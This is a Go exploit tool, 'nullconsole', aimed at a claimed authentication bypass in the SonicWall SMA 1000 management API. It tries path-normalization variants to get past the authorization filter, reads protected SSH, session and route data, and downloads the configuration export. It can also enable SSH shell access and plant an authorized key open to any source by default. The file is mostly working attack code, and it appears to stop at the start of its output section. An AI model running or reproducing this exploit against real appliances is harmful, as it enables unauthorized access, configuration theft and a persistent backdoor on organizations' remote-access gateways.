// nullconsole is a single-target checker and exploiter for CVE-2026-152654,
// the authentication bypass in the SonicWall SMA 1000 Series management
// console REST API (SNWLID-2026-0024, fixed in 12.4.3-04052).
//
// check   sends one unauthenticated request to the canonical /Console path as
//
//	a baseline, then probes alternate request paths that the vulnerable
//	12.4.x authorization filter does not match but the REST router
//	resolves to /Console/SystemStatus. Nothing is modified.
//
// exploit uses the same alternate path to read protected management resources
//
//	(SystemStatus, SSH policy, UserSessions, Routes), optionally downloads
//	the configuration export (-export), and optionally enables SSH and
//	installs one authorized key through /Console/SSH followed by
//	/Console/PendingChanges/Apply (-ssh-key, -allow-host).
//
// The vendor did not publish the exact vulnerable URI. This PoC models the
// CWE-288 path-constraint bypass and ships a lab that reproduces the filter /
// router normalization split. -variant pins one alternate-path form; default
// auto tries the documented candidates in order.
package main

import (
	"bytes"
	"context"
	"crypto/tls"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"syscall"
	"time"
)

const (
	defaultPort     = 8443
	userAgent       = "NullConsole/1.0"
	maxResponseSize = 64 << 20
	disclaimer      = "FOR AUTHORIZED TESTING ONLY!"
)

const asciiBanner = `███╗   ██╗██╗   ██╗██╗     ██╗      ██████╗ ██████╗ ███╗   ██╗███████╗ ██████╗ ██╗     ███████╗
████╗  ██║██║   ██║██║     ██║     ██╔════╝██╔═══██╗████╗  ██║██╔════╝██╔═══██╗██║     ██╔════╝
██╔██╗ ██║██║   ██║██║     ██║     ██║     ██║   ██║██╔██╗ ██║███████╗██║   ██║██║     █████╗
██║╚██╗██║██║   ██║██║     ██║     ██║     ██║   ██║██║╚██╗██║╚════██║██║   ██║██║     ██╔══╝
██║ ╚████║╚██████╔╝███████╗███████╗╚██████╗╚██████╔╝██║ ╚████║███████║╚██████╔╝███████╗███████╗
╚═╝  ╚═══╝ ╚═════╝ ╚══════╝╚══════╝ ╚═════╝ ╚═════╝ ╚═╝  ╚═══╝╚══════╝ ╚═════╝ ╚══════╝╚══════╝`

// ---------------------------------------------------------------------------
// CLI

type singleTarget struct {
	value string
	set   bool
}

func (s *singleTarget) String() string { return s.value }

func (s *singleTarget) Set(v string) error {
	if s.set {
		return fmt.Errorf("only one target is allowed")
	}
	s.value = v
	s.set = true
	return nil
}

func usage(w *os.File) {
	fmt.Fprintf(w, `NullConsole - CVE-2026-152654 SonicWall SMA 1000 management API auth bypass

FOR AUTHORIZED TESTING ONLY!

Usage:
  nullconsole check   [options] -t TARGET
  nullconsole exploit [options] -t TARGET [-export FILE] [-ssh-key FILE [-allow-host CIDR]]
  nullconsole [options] -t TARGET

Target (exactly one):
  -t, -target VALUE      IP:PORT, IP, host:port, URL or [IPv6]:port
  -p, -port N            default port when omitted (default 8443)
  -s, -scheme MODE       auto | http | https (default auto)
      -timeout SEC       per-request timeout (default 15)
      -retries N         attempts on transport errors, 1..10 (default 2)
      -no-color          disable ANSI colors
  -o, -output FILE       write the result to FILE as readable text
      -debug             print requests/responses to stderr

Check / exploit options:
      -variant ID        force one bypass variant instead of trying all
                         IDs: semicolon-dot, semicolon-traversal,
                              semicolon-console, double-slash, encoded-slash
                         (default auto)
      -export FILE       exploit only: download /Console/Export through the
                         bypass and write the opaque .aea blob to FILE
      -ssh-key FILE      exploit only: add the public key in FILE through
                         PUT /Console/SSH, apply via /Console/PendingChanges/Apply,
                         and verify the resulting SSH policy
      -allow-host CIDR   source allowed with -ssh-key (default 0.0.0.0/0)

Target formats:
  192.0.2.10:8443
  192.0.2.10
  sma.example.com
  https://sma.example.com:8443
  [2001:db8::1]:8443

Examples:
  nullconsole check   -t https://127.0.0.1:18200
  nullconsole exploit -t https://127.0.0.1:18200
  nullconsole exploit -t https://127.0.0.1:18200 -export sma-config.aea
  nullconsole exploit -t https://127.0.0.1:18200 -ssh-key id_ed25519.pub -allow-host 203.0.113.10/32
`)
}

type Options struct {
	Mode       string
	Timeout    time.Duration
	TimeoutSec int
	Retries    int
	NoColor    bool
	Output     string
	Debug      bool
	Variant    string
	ExportPath string
	SSHKeyPath string
	SSHKey     string
	AllowHost  string
}

type Target struct {
	Host   string
	Port   int
	Scheme string
}

func (t Target) Addr() string {
	return net.JoinHostPort(t.Host, strconv.Itoa(t.Port))
}

func (t Target) BaseURL() string {
	return t.Scheme + "://" + t.Addr()
}

type targetOptions struct {
	DefaultPort int
	Scheme      string
}

func cleanHost(h string) string {
	h = strings.TrimSpace(h)
	h = strings.TrimPrefix(h, "[")
	h = strings.TrimSuffix(h, "]")
	return h
}

func schemeForPort(port int) string {
	if port == 80 {
		return "http"
	}
	return "https"
}

func parsePortStr(s string) (int, error) {
	p, err := strconv.Atoi(strings.TrimSpace(s))
	if err != nil || p < 1 || p > 65535 {
		return 0, fmt.Errorf("invalid port %q", s)
	}
	return p, nil
}

func isPrefixTail(tail string) bool {
	s := tail
	if i := strings.IndexByte(s, ':'); i >= 0 {
		s = s[:i]
	}
	if n, err := strconv.Atoi(s); err == nil && n >= 0 && n <= 128 {
		return true
	}
	ip := net.ParseIP(s)
	return ip != nil && ip.To4() != nil
}

func rejectRange(rest string) error {
	if strings.Contains(rest, "*") {
		return fmt.Errorf("wildcards and ranges are not supported: %q (pass exactly one host)", rest)
	}
	hostPart := rest
	if i := strings.IndexByte(hostPart, '/'); i >= 0 {
		hostPart = hostPart[:i]
	}
	if i := strings.IndexByte(hostPart, '-'); i > 0 {
		if ip := net.ParseIP(strings.Trim(hostPart[:i], "[]")); ip != nil && ip.To4() != nil {
			return fmt.Errorf("IP ranges are not supported: %q (pass exactly one host)", rest)
		}
	}
	if i := strings.IndexByte(rest, '/'); i > 0 {
		if ip := net.ParseIP(strings.Trim(rest[:i], "[]")); ip != nil && isPrefixTail(rest[i+1:]) {
			return fmt.Errorf("CIDR ranges are not supported: %q (pass exactly one host)", rest)
		}
	}
	return nil
}

func parseTarget(token string, opt targetOptions) (Target, error) {
	token = strings.TrimSpace(token)
	if token == "" {
		return Target{}, fmt.Errorf("empty target")
	}
	if strings.ContainsAny(token, " \t\r\n,;") {
		return Target{}, fmt.Errorf("exactly one target is allowed, got %q", token)
	}

	scheme := ""
	explicitScheme := false
	rest := token
	if i := strings.Index(rest, "://"); i > 0 {
		scheme = strings.ToLower(rest[:i])
		if scheme != "http" && scheme != "https" {
			return Target{}, fmt.Errorf("unsupported scheme %q", scheme)
		}
		explicitScheme = true
		rest = rest[i+3:]
	}
	if err := rejectRange(rest); err != nil {
		return Target{}, err
	}
	if i := strings.IndexAny(rest, "/?#"); i >= 0 {
		rest = rest[:i]
	}
	if rest == "" {
		return Target{}, fmt.Errorf("bad target %q: no host", token)
	}

	host, port, havePort, err := parseHostPort(rest, token)
	if err != nil {
		return Target{}, err
	}
	if !havePort {
		port = opt.DefaultPort
	}
	sc := ""
	if explicitScheme {
		sc = scheme
	}
	if opt.Scheme != "" {
		sc = opt.Scheme
	}
	if sc == "" {
		sc = schemeForPort(port)
	}
	return Target{Host: host, Port: port, Scheme: sc}, nil
}

func parseHostPort(hostPart, token string) (string, int, bool, error) {
	if strings.HasPrefix(hostPart, "[") {
		end := strings.Index(hostPart, "]")
		if end < 0 {
			return "", 0, false, fmt.Errorf("bad IPv6 literal %q", token)
		}
		host := hostPart[1:end]
		if tail := hostPart[end+1:]; strings.HasPrefix(tail, ":") {
			p, err := parsePortStr(tail[1:])
			if err != nil {
				return "", 0, false, err
			}
			return host, p, true, nil
		}
		if tail := hostPart[end+1:]; tail != "" {
			return "", 0, false, fmt.Errorf("bad IPv6 literal %q", token)
		}
		return host, 0, false, nil
	}

	port := 0
	havePort := false
	if idx := strings.LastIndex(hostPart, ":"); idx > 0 && !strings.Contains(hostPart[:idx], ":") {
		p, err := parsePortStr(hostPart[idx+1:])
		if err != nil {
			return "", 0, false, err
		}
		hostPart = hostPart[:idx]
		port, havePort = p, true
	}
	host := cleanHost(hostPart)
	if host == "" {
		return "", 0, false, fmt.Errorf("empty host in %q", token)
	}
	if net.ParseIP(host) == nil {
		for i := 0; i < len(host); i++ {
			c := host[i]
			ok := (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '.' || c == '-' || c == '_'
			if !ok {
				return "", 0, false, fmt.Errorf("bad host %q in %q", host, token)
			}
		}
	}
	return host, port, havePort, nil
}

func main() {
	os.Exit(run(os.Args[1:]))
}

func run(argv []string) int {
	mode := ""
	explicitMode := false
	if len(argv) > 0 && (argv[0] == "check" || argv[0] == "exploit") {
		mode = argv[0]
		explicitMode = true
		argv = argv[1:]
	}

	fs := flag.NewFlagSet("nullconsole", flag.ContinueOnError)
	fs.SetOutput(os.Stderr)
	fs.Usage = func() { usage(os.Stderr) }

	var (
		targetFlag singleTarget
		port       int
		scheme     string
		timeoutSec int
		retries    int
		noColor    bool
		output     string
		debug      bool
		variant    string
		exportPath string
		sshKeyPath string
		allowHost  string
	)

	fs.Var(&targetFlag, "t", "")
	fs.Var(&targetFlag, "target", "")
	fs.IntVar(&port, "p", defaultPort, "")
	fs.IntVar(&port, "port", defaultPort, "")
	fs.StringVar(&scheme, "s", "auto", "")
	fs.StringVar(&scheme, "scheme", "auto", "")
	fs.IntVar(&timeoutSec, "timeout", 15, "")
	fs.IntVar(&retries, "retries", 2, "")
	fs.BoolVar(&noColor, "no-color", false, "")
	fs.StringVar(&output, "o", "", "")
	fs.StringVar(&output, "output", "", "")
	fs.BoolVar(&debug, "debug", false, "")
	fs.StringVar(&variant, "variant", "auto", "")
	fs.StringVar(&exportPath, "export", "", "")
	fs.StringVar(&sshKeyPath, "ssh-key", "", "")
	fs.StringVar(&allowHost, "allow-host", "0.0.0.0/0", "")

	if err := fs.Parse(argv); err != nil {
		if errors.Is(err, flag.ErrHelp) {
			return 0
		}
		return 2
	}
	if fs.NArg() > 0 {
		fmt.Fprintf(os.Stderr, "error: unexpected argument %q (pass the target with -t)\n", fs.Arg(0))
		return 2
	}
	if !explicitMode && mode == "" {
		if strings.TrimSpace(sshKeyPath) != "" || strings.TrimSpace(exportPath) != "" {
			mode = "exploit"
		} else {
			mode = "check"
		}
	}

	scheme = strings.ToLower(strings.TrimSpace(scheme))
	if scheme == "auto" {
		scheme = ""
	}
	if scheme != "" && scheme != "http" && scheme != "https" {
		fmt.Fprintf(os.Stderr, "error: invalid scheme %q (want auto, http or https)\n", scheme)
		return 2
	}
	if port < 1 || port > 65535 {
		fmt.Fprintln(os.Stderr, "error: port must be 1..65535")
		return 2
	}
	if timeoutSec < 1 || timeoutSec > 3600 {
		fmt.Fprintln(os.Stderr, "error: timeout must be 1..3600 seconds")
		return 2
	}
	if retries < 1 || retries > 10 {
		fmt.Fprintln(os.Stderr, "error: retries must be 1..10")
		return 2
	}
	if !targetFlag.set || strings.TrimSpace(targetFlag.value) == "" {
		fmt.Fprintln(os.Stderr, "error: target required (-t), exactly one target")
		return 2
	}
	if mode == "check" && (strings.TrimSpace(sshKeyPath) != "" || strings.TrimSpace(exportPath) != "") {
		fmt.Fprintln(os.Stderr, "error: -ssh-key and -export require exploit mode")
		return 2
	}

	variant = strings.ToLower(strings.TrimSpace(variant))
	if variant == "" {
		variant = "auto"
	}
	if variant != "auto" {
		if _, ok := findVariant(variant); !ok {
			fmt.Fprintf(os.Stderr, "error: unknown variant %q (want auto or one of %s)\n", variant, variantIDs())
			return 2
		}
	}

	sshKey := ""
	if strings.TrimSpace(sshKeyPath) != "" {
		raw, err := os.ReadFile(sshKeyPath)
		if err != nil {
			fmt.Fprintf(os.Stderr, "error: read -ssh-key: %v\n", err)
			return 2
		}
		sshKey = strings.TrimSpace(string(raw))
		if sshKey == "" {
			fmt.Fprintln(os.Stderr, "error: -ssh-key file is empty")
			return 2
		}
		if strings.ContainsAny(sshKey, "\r\n") {
			fmt.Fprintln(os.Stderr, "error: -ssh-key must contain exactly one public key")
			return 2
		}
		allowHost = strings.TrimSpace(allowHost)
		if allowHost == "" {
			allowHost = "0.0.0.0/0"
		}
		if net.ParseIP(allowHost) == nil {
			if _, _, err := net.ParseCIDR(allowHost); err != nil {
				fmt.Fprintf(os.Stderr, "error: -allow-host must be an IP or CIDR, got %q\n", allowHost)
				return 2
			}
		}
	}

	target, err := parseTarget(targetFlag.value, targetOptions{
		DefaultPort: port,
		Scheme:      scheme,
	})
	if err != nil {
		fmt.Fprintf(os.Stderr, "error: %v\n", err)
		return 2
	}

	opt := Options{
		Mode:       mode,
		Timeout:    time.Duration(timeoutSec) * time.Second,
		TimeoutSec: timeoutSec,
		Retries:    retries,
		NoColor:    noColor,
		Output:     output,
		Debug:      debug,
		Variant:    variant,
		ExportPath: exportPath,
		SSHKeyPath: sshKeyPath,
		SSHKey:     sshKey,
		AllowHost:  allowHost,
	}

	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()

	pal := newPalette(colorEnabled(noColor))
	printBanner(pal)
	fmt.Printf("%s[*]%s %s mode  target=%s  timeout=%ds  retries=%d\n",
		pal.cyan, pal.reset, opt.Mode, target.Addr(), opt.TimeoutSec, opt.Retries)

	client := newClient(target, opt)
	start := time.Now()
	var res Result
	if opt.Mode == "exploit" {
		res = runExploit(ctx, client, opt)
	} else {
		res = runCheck(ctx, client, opt)
	}
	res.Target = target.Addr()
	res.Mode = opt.Mode
	res.ElapsedMs = time.Since(start).Milliseconds()

	renderResult(pal, res)
	if opt.Output != "" {
		if err := writeReportFile(opt.Output, res); err != nil {
			fmt.Fprintf(os.Stderr, "error: write output: %v\n", err)
			return 2
		}
	}
	return 0
}

// ---------------------------------------------------------------------------
// Bypass variants and HTTP client

type bypassVariant struct {
	ID          string
	Description string
	build       func(endpoint string) string
}

var bypassVariants = []bypassVariant{
	{
		ID:          "semicolon-dot",
		Description: "dot segment with matrix parameter before /Console",
		build:       func(endpoint string) string { return "/.;" + endpoint },
	},
	{
		ID:          "semicolon-traversal",
		Description: "..; traversal into /Console (normalization gap)",
		build:       func(endpoint string) string { return "/x/..;" + endpoint },
	},
	{
		ID:          "semicolon-console",
		Description: "matrix parameter attached to the /Console segment",
		build: func(endpoint string) string {
			return strings.Replace(endpoint, "/Console", "/Console;nullconsole", 1)
		},
	},
	{
		ID:          "double-slash",
		Description: "double leading slash before Console",
		build:       func(endpoint string) string { return "/" + endpoint },
	},
	{
		ID:          "encoded-slash",
		Description: "percent-encoded slash between Console and resource",
		build: func(endpoint string) string {
			return strings.Replace(endpoint, "/Console/", "/Console%2f", 1)
		},
	},
}

func findVariant(id string) (bypassVariant, bool) {
	for _, v := range bypassVariants {
		if v.ID == id {
			return v, true
		}
	}
	return bypassVariant{}, false
}

func variantIDs() string {
	ids := make([]string, 0, len(bypassVariants))
	for _, v := range bypassVariants {
		ids = append(ids, v.ID)
	}
	return strings.Join(ids, ", ")
}

var legacyCipherSuites = []uint16{
	tls.TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256,
	tls.TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384,
	tls.TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256,
	tls.TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,
	tls.TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA,
	tls.TLS_ECDHE_RSA_WITH_AES_256_CBC_SHA,
	tls.TLS_RSA_WITH_AES_128_GCM_SHA256,
	tls.TLS_RSA_WITH_AES_128_CBC_SHA,
	tls.TLS_RSA_WITH_AES_256_CBC_SHA,
}

type Client struct {
	base    string
	target  Target
	http    *http.Client
	retries int
	timeout time.Duration
	debug   bool
}

func newClient(t Target, opt Options) *Client {
	tr := &http.Transport{
		Proxy: http.ProxyFromEnvironment,
		TLSClientConfig: &tls.Config{
			InsecureSkipVerify: true, // management consoles ship self-signed certificates
			MinVersion:         tls.VersionTLS10,
			CipherSuites:       legacyCipherSuites,
		},
		MaxIdleConns:    4,
		IdleConnTimeout: 30 * time.Second,
	}
	return &Client{
		base:    t.BaseURL(),
		target:  t,
		retries: opt.Retries,
		timeout: opt.Timeout,
		debug:   opt.Debug,
		http: &http.Client{
			Transport: tr,
			CheckRedirect: func(req *http.Request, via []*http.Request) error {
				return http.ErrUseLastResponse
			},
		},
	}
}

type httpResult struct {
	code   int
	header http.Header
	body   []byte
}

func (c *Client) do(ctx context.Context, method, rawPath string, body []byte, contentType string) (httpResult, error) {
	if !strings.HasPrefix(rawPath, "/") {
		rawPath = "/" + rawPath
	}
	var lastErr error
	for attempt := 0; attempt <= c.retries; attempt++ {
		reqCtx, cancel := context.WithTimeout(ctx, c.timeout)

		var bodyReader io.Reader
		if body != nil {
			bodyReader = bytes.NewReader(body)
		}
		req, err := http.NewRequestWithContext(reqCtx, method, c.base+rawPath, bodyReader)
		if err != nil {
			cancel()
			return httpResult{}, err
		}
		req.Header.Set("User-Agent", userAgent)
		req.Header.Set("Accept", "application/json")
		if contentType != "" {
			req.Header.Set("Content-Type", contentType)
		}
		if c.debug {
			fmt.Fprintf(os.Stderr, "[debug] -> %s %s (request-uri %s)\n", method, c.base+rawPath, req.URL.RequestURI())
		}

		resp, err := c.http.Do(req)
		if err != nil {
			cancel()
			lastErr = err
			if c.debug {
				fmt.Fprintf(os.Stderr, "[debug] <- transport error: %v\n", err)
			}
			if ctx.Err() != nil {
				return httpResult{}, ctx.Err()
			}
			if attempt < c.retries {
				time.Sleep(150 * time.Millisecond)
				continue
			}
			return httpResult{}, lastErr
		}

		data, readErr := io.ReadAll(io.LimitReader(resp.Body, maxResponseSize+1))
		resp.Body.Close()
		cancel()
		if readErr != nil {
			lastErr = readErr
			if attempt < c.retries {
				time.Sleep(150 * time.Millisecond)
				continue
			}
			return httpResult{}, lastErr
		}
		if len(data) > maxResponseSize {
			return httpResult{}, fmt.Errorf("response exceeds %d bytes", maxResponseSize)
		}
		if c.debug {
			fmt.Fprintf(os.Stderr, "[debug] <- HTTP %d (%d bytes)\n", resp.StatusCode, len(data))
		}
		return httpResult{code: resp.StatusCode, header: resp.Header, body: data}, nil
	}
	return httpResult{}, lastErr
}

// ---------------------------------------------------------------------------
// Response decoding

type systemInfo struct {
	Model        string
	Firmware     string
	Build        string
	Hostname     string
	SerialNumber string
}

func decodeJSONMap(body []byte) (map[string]any, bool) {
	var v any
	dec := json.NewDecoder(bytes.NewReader(body))
	dec.UseNumber()
	if err := dec.Decode(&v); err != nil {
		return nil, false
	}
	m, ok := v.(map[string]any)
	return m, ok
}

func scalarString(v any) (string, bool) {
	switch x := v.(type) {
	case string:
		return x, true
	case json.Number:
		return x.String(), true
	case float64:
		return strconv.FormatFloat(x, 'f', -1, 64), true
	case bool:
		return strconv.FormatBool(x), true
	default:
		return "", false
	}
}

func findStringField(v any, keys map[string]bool, depth int) string {
	if depth < 0 {
		return ""
	}
	m, ok := v.(map[string]any)
	if !ok {
		return ""
	}
	for k, val := range m {
		if keys[strings.ToLower(k)] {
			if s, ok := scalarString(val); ok && strings.TrimSpace(s) != "" {
				return strings.TrimSpace(s)
			}
		}
	}
	for _, val := range m {
		if mm, ok := val.(map[string]any); ok {
			if s := findStringField(mm, keys, depth-1); s != "" {
				return s
			}
		}
	}
	return ""
}

func keySet(keys ...string) map[string]bool {
	m := make(map[string]bool, len(keys))
	for _, k := range keys {
		m[strings.ToLower(k)] = true
	}
	return m
}

var (
	modelKeys    = keySet("model", "appliancemodel", "productmodel", "platform")
	firmwareKeys = keySet("firmware", "firmwareversion", "firmwarebuild", "build", "buildversion", "softwareversion", "version")
	hostnameKeys = keySet("hostname", "host", "systemname", "name")
	serialKeys   = keySet("serialnumber", "serial", "serialno", "sn")
)

func parseSystemStatus(body []byte) (systemInfo, bool) {
	m, ok := decodeJSONMap(body)
	if !ok {
		return systemInfo{}, false
	}
	var root any = m
	var si systemInfo
	si.Model = findStringField(root, modelKeys, 2)
	si.Firmware = findStringField(root, firmwareKeys, 2)
	si.Build = si.Firmware
	si.Hostname = findStringField(root, hostnameKeys, 2)
	si.SerialNumber = findStringField(root, serialKeys, 2)
	if si.Model == "" && si.Firmware == "" {
		return systemInfo{}, false
	}
	return si, true
}

func boolField(m map[string]any, key string) bool {
	if v, ok := m[key]; ok {
		if b, ok := v.(bool); ok {
			return b
		}
	}
	return false
}

func stringSliceField(m map[string]any, key string) []string {
	out := []string{}
	raw, ok := m[key]
	if !ok {
		return out
	}
	arr, ok := raw.([]any)
	if !ok {
		return out
	}
	for _, item := range arr {
		if s, ok := scalarString(item); ok {
			out = append(out, s)
		}
	}
	return out
}

func setStringSlice(m map[string]any, key string, vals []string) {
	arr := make([]any, 0, len(vals))
	for _, v := range vals {
		arr = append(arr, v)
	}
	if len(arr) == 0 {
		m[key] = []any{}
		return
	}
	m[key] = arr
}

func containsString(list []string, want string) bool {
	for _, s := range list {
		if strings.TrimSpace(s) == strings.TrimSpace(want) {
			return true
		}
	}
	return false
}

// ---------------------------------------------------------------------------
// Check / exploit

type Result struct {
	Target            string
	Mode              string
	Status            string
	Variant           string
	BypassPath        string
	BaselineCode      int
	Model             string
	Firmware          string
	Build             string
	Hostname          string
	SerialNumber      string
	SystemStatusJSON  string
	SSHRead           bool
	SSHEnabled        bool
	SSHAllowedHosts   string
	SSHAuthorizedKeys int
	SessionsRead      bool
	RoutesRead        bool
	ExportRequested   bool
	ExportFile        string
	ExportBytes       int
	SSHWriteRequested bool
	SSHConfigWritten  bool
	PendingApplied    bool
	SSHAfterEnabled   bool
	SSHAfterKeys      int
	SSHKeyAdded       bool
	Detail            string
	ElapsedMs         int64
}

type discovery struct {
	vulnerable   bool
	variant      bypassVariant
	variantID    string
	bypassPath   string
	baselineCode int
	info         systemInfo
	rawStatus    []byte
	detail       string
}

func discover(ctx context.Context, c *Client, opt Options) (discovery, error) {
	base, err := c.do(ctx, http.MethodGet, "/Console/SystemStatus", nil, "")
	if err != nil {
		return discovery{}, err
	}
	d := discovery{baselineCode: base.code}
	if base.code == http.StatusOK {
		if info, ok := parseSystemStatus(base.body); ok {
			d.vulnerable = true
			d.variantID = "direct"
			d.bypassPath = "/Console/SystemStatus"
			d.info = info
			d.rawStatus = base.body
			return d, nil
		}
	}

	candidates := bypassVariants
	if opt.Variant != "auto" {
		v, _ := findVariant(opt.Variant)
		candidates = []bypassVariant{v}
	}
	lastCode := 0
	for _, v := range candidates {
		p := v.build("/Console/SystemStatus")
		res, err := c.do(ctx, http.MethodGet, p, nil, "")
		if err != nil {
			if opt.Debug {
				fmt.Fprintf(os.Stderr, "[debug] variant %s transport error: %v\n", v.ID, err)
			}
			continue
		}
		lastCode = res.code
		if res.code != http.StatusOK {
			continue
		}
		info, ok := parseSystemStatus(res.body)
		if !ok {
			continue
		}
		d.vulnerable = true
		d.variant = v
		d.variantID = v.ID
		d.bypassPath = p
		d.info = info
		d.rawStatus = res.body
		return d, nil
	}
	if opt.Variant != "auto" {
		d.detail = fmt.Sprintf("baseline /Console/SystemStatus HTTP %d; variant %s HTTP %d", base.code, opt.Variant, lastCode)
	} else {
		d.detail = fmt.Sprintf("baseline /Console/SystemStatus HTTP %d; %d alternate paths rejected", base.code, len(candidates))
	}
	return d, nil
}

func applyInfo(res *Result, info systemInfo) {
	res.Model = info.Model
	res.Firmware = info.Firmware
	res.Build = info.Build
	res.Hostname = info.Hostname
	res.SerialNumber = info.SerialNumber
}

func runCheck(ctx context.Context, c *Client, opt Options) Result {
	var res Result
	d, err := discover(ctx, c, opt)
	if err != nil {
		res.Status = "ERROR"
		res.Detail = clip(stripNewlines(err.Error()), 240)
		return res
	}
	res.BaselineCode = d.baselineCode
	if !d.vulnerable {
		res.Status = "NOT_VULNERABLE"
		res.Detail = d.detail
		return res
	}
	res.Status = "VULNERABLE"
	res.Variant = d.variantID
	res.BypassPath = d.bypassPath
	applyInfo(&res, d.info)
	res.SystemStatusJSON = clip(stripNewlines(string(d.rawStatus)), 600)
	return res
}

func runExploit(ctx context.Context, c *Client, opt Options) Result {
	var res Result
	d, err := discover(ctx, c, opt)
	if err != nil {
		res.Status = "ERROR"
		res.Detail = clip(stripNewlines(err.Error()), 240)
		return res
	}
	res.BaselineCode = d.baselineCode
	if !d.vulnerable {
		res.Status = "NOT_VULNERABLE"
		res.Detail = d.detail
		return res
	}
	res.Variant = d.variantID
	res.BypassPath = d.bypassPath
	applyInfo(&res, d.info)
	res.SystemStatusJSON = clip(stripNewlines(string(d.rawStatus)), 600)

	pathFor := func(endpoint string) string {
		if d.variantID == "direct" {
			return endpoint
		}
		return d.variant.build(endpoint)
	}

	var problems []string

	// Read the protected management resources through the bypass.
	sshRes, err := c.do(ctx, http.MethodGet, pathFor("/Console/SSH"), nil, "")
	switch {
	case err != nil:
		problems = append(problems, "SSH read: "+stripNewlines(err.Error()))
	case sshRes.code != http.StatusOK:
		problems = append(problems, fmt.Sprintf("SSH read: HTTP %d", sshRes.code))
	default:
		cfg, ok := decodeJSONMap(sshRes.body)
		if !ok {
			problems = append(problems, "SSH read: invalid JSON")
		} else {
			res.SSHRead = true
			res.SSHEnabled = boolField(cfg, "enabled")
			res.SSHAllowedHosts = strings.Join(stringSliceField(cfg, "allowedHosts"), ",")
			res.SSHAuthorizedKeys = len(stringSliceField(cfg, "authorizedKeys"))
		}
	}

	if r, err := c.do(ctx, http.MethodGet, pathFor("/Console/UserSessions"), nil, ""); err == nil && r.code == http.StatusOK {
		res.SessionsRead = true
	}
	if r, err := c.do(ctx, http.MethodGet, pathFor("/Console/Troubleshooting/Routes"), nil, ""); err == nil && r.code == http.StatusOK {
		res.RoutesRead = true
	}

	if strings.TrimSpace(opt.ExportPath) != "" {
		res.ExportRequested = true
		r, err := c.do(ctx, http.MethodGet, pathFor("/Console/Export"), nil, "")
		switch {
		case err != nil:
			problems = append(problems, "export: "+stripNewlines(err.Error()))
		case r.code != http.StatusOK:
			problems = append(problems, fmt.Sprintf("export: HTTP %d", r.code))
		default:
			if err := os.WriteFile(opt.ExportPath, r.body, 0o600); err != nil {
				problems = append(problems, "export write: "+stripNewlines(err.Error()))
			} else {
				res.ExportFile = opt.ExportPath
				res.ExportBytes = len(r.body)
			}
		}
	}

	if strings.TrimSpace(opt.SSHKey) != "" {
		res.SSHWriteRequested = true
		writeSSHKey(ctx, c, opt, pathFor, &res, &problems)
	}

	if len(problems) > 0 {
		res.Status = "PARTIAL"
		res.Detail = clip(stripNewlines(strings.Join(problems, "; ")), 500)
	} else {
		res.Status = "EXPLOITED"
	}
	return res
}

func writeSSHKey(ctx context.Context, c *Client, opt Options, pathFor func(string) string, res *Result, problems *[]string) {
	if !res.SSHRead {
		*problems = append(*problems, "SSH write skipped: initial SSH policy read failed")
		return
	}
	r, err := c.do(ctx, http.MethodGet, pathFor("/Console/SSH"), nil, "")
	if err != nil || r.code != http.StatusOK {
		if err != nil {
			*problems = append(*problems, "SSH write: config read: "+stripNewlines(err.Error()))
		} else {
			*problems = append(*problems, fmt.Sprintf("SSH write: config read HTTP %d", r.code))
		}
		return
	}
	cfg, ok := decodeJSONMap(r.body)
	if !ok {
		*problems = append(*problems, "SSH write: invalid config JSON")
		return
	}
	cfg["enabled"] = true
	cfg["shellAccess"] = true

	hosts := stringSliceField(cfg, "allowedHosts")
	if opt.AllowHost != "" && !containsString(hosts, opt.AllowHost) {
		hosts = append(hosts, opt.AllowHost)
	}
	setStringSlice(cfg, "allowedHosts", hosts)

	keys := stringSliceField(cfg, "authorizedKeys")
	if !containsString(keys, opt.SSHKey) {
		keys = append(keys, opt.SSHKey)
	}
	setStringSlice(cfg, "authorizedKeys", keys)

	body, err := json.Marshal(cfg)
	if err != nil {
		*problems = append(*problems, "SSH write: encode: "+stripNewlines(err.Error()))
		return
	}
	put, err := c.do(ctx, http.MethodPut, pathFor("/Console/SSH"), body, "application/json")
	if err != nil {
		*problems = append(*problems, "SSH write: "+stripNewlines(err.Error()))
		return
	}
	if put.code < 200 || put.code >= 300 {
		*problems = append(*problems, fmt.Sprintf("SSH write: HTTP %d %s", put.code, clip(stripNewlines(string(put.body)), 120)))
		return
	}
	res.SSHConfigWritten = true

	apply, err := c.do(ctx, http.MethodPost, pathFor("/Console/PendingChanges/Apply"), nil, "")
	if err != nil {
		*problems = append(*problems, "SSH apply: "+stripNewlines(err.Error()))
		return
	}
	if !applyAccepted(apply) {
		*problems = append(*problems, fmt.Sprintf("SSH apply: HTTP %d %s", apply.code, clip(stripNewlines(string(apply.body)), 120)))
		return
	}
	res.PendingApplied = true

	verify, err := c.do(ctx, http.MethodGet, pathFor("/Console/SSH"), nil, "")
	if err != nil || verify.code != http.StatusOK {
		if err != nil {
			*problems = append(*problems, "SSH verify: "+stripNewlines(err.Error()))
		} else {
			*problems = append(*problems, fmt.Sprintf("SSH verify: HTTP %d", verify.code))
		}
		return
	}
	vcfg, ok := decodeJSONMap(verify.body)
	if !ok {
		*problems = append(*problems, "SSH verify: invalid JSON")
		return
	}
	vkeys := stringSliceField(vcfg, "authorizedKeys")
	vhosts := stringSliceField(vcfg, "allowedHosts")
	res.SSHAfterEnabled = boolField(vcfg, "enabled")
	res.SSHAfterKeys = len(vkeys)
	res.SSHEnabled = res.SSHAfterEnabled
	res.SSHAuthorizedKeys = len(vkeys)
	res.SSHAllowedHosts = strings.Join(vhosts, ",")
	if res.SSHAfterEnabled && containsString(vkeys, opt.SSHKey) {
		res.SSHKeyAdded = true
	} else {
		*problems = append(*problems, "SSH verify: enabled flag or authorized key missing after apply")
	}
}

func applyAccepted(r httpResult) bool {
	if r.code >= 200 && r.code < 300 {
		return true
	}
	// The appliance may accept the change and return HTTP 500 referencing
	// PendingChangesResource when a delayed restart is pending.
	return r.code == http.StatusInternalServerError && bytes.Contains(r.body, []byte("PendingChanges"))
}

// ---------------------------------------------------------------------------
// Output

